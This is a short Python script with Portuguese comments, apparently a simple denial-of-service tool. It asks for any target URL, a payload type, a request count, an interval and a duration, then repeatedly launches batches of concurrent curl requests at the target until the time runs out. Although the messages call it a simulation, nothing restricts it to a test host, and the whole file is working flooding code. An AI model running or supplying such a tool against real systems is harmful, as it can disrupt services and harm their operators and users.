import subprocess
import time
import os

# def setupEnviroment():
#     try:
#         with open("index.html", "w") as f:
#             f.write("<h1>Target Server</h1>")
#         print(f"[+] Ambiente Preparado (index criado).")
#     except Exception as e:
#         print(f"[-] Erro ao preparar ambiente: {e}")

def executeCurlRequest(url, payloadType="none", data=None):
    command =["curl", "-Is", "-o", "/dev/null", url]
    payloadMap = {
        "form": ["-d", data],
        "multipart": ["-F", data],
        "json": ["-H", "Content-Type: application/json", "-d", data],
        "header": ["-H", data]
    }

    if payloadType in payloadMap and data:
        command.extend(payloadMap[payloadType])

    return subprocess.Popen(command,
                          stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL)

def getUserInputs():
    urlTarget = input("Digite a URL alvo: ")
    print("\nTipos de Payload: [1] None | [2] Form | [3] Multipart | [4] JSON | [5] Header")
    choice = input("Escolha o tipo: ")
    dataContent = None
    if choice != "1":
        dataContent = input("digite os dados de payload (ex: user=admin ou {{\"key\":\"val\"}}): ")
    reqCount = int(input("Quantidade de requisições por ciclo: "))
    waitTime = int(input("Intervalo entre ciclos (segundos): "))
    totalDuration = int(input("Duração total do ataque (segundos): "))
    return urlTarget, choice, dataContent, reqCount, waitTime, totalDuration
    
def prepareAttack(urlTarget, choice, dataContent, reqCount, waitTime, totalDuration):
    typeMap = {"1": "none", "2": "form", "3": "multipart", "4": "json", "5": "header"}
    try:
        return{

             "url":urlTarget, 
             "count": int(reqCount), 
             "delay": int(waitTime), 
             "duration": int(totalDuration),
             "type": typeMap.get(choice, "none"),
             "data": dataContent
        }
    except ValueError:
        print("[-] Erro crítico: Count, Delay e Duration precisam ser números inteiros.")
        return None

def runAttackBatch(attackFunction, url, count, delay, pType, pData):
    currentBatch = []
    for i in range(count):
        process = attackFunction(url, pType, pData)
        currentBatch.append(process)
    
    print(f"[*] Batch de {pType} disparado contra {url}. Aguardando {delay}s...")
    time.sleep(delay)
    return currentBatch

def simpleDosAttack():
    # setupEnviroment()
    dataInputs = getUserInputs()
    data = prepareAttack(*dataInputs)
    if not data:
        return
    allProcesses = []
    startTime = time.time()
    endTime = startTime + data['duration']

    print(f"\n[!] Iniciando Simulação em: {data['url']} por {data['duration']}s")

    try:
        while time.time() < endTime:
            batch = runAttackBatch(executeCurlRequest, 
                                   data['url'], 
                                   data['count'], 
                                   data['delay'],
                                   data['type'],
                                   data['data'])
            allProcesses.extend(batch)
            allProcesses = [p for p in allProcesses if p.poll() is None]
            remaining = int(endTime - time.time())
            if remaining > 0:
                print(f"[i] Tempo restante: {remaining}s")

        print("\n[+] Tempo limite atingido.")

    except KeyboardInterrupt:
        print("\n\n[!] Interrompido pelo usuário.")
    
    finally:
        print("[*] Efetuando cleanup de processos...")
        for p in allProcesses:
            p.terminate()
        
        if os.path.exists("index.html"):
            os.remove("index.html")
            
        print("[+] Todos os processos encerrados e arquivos removidos.")
        
if __name__ == "__main__":
    simpleDosAttack()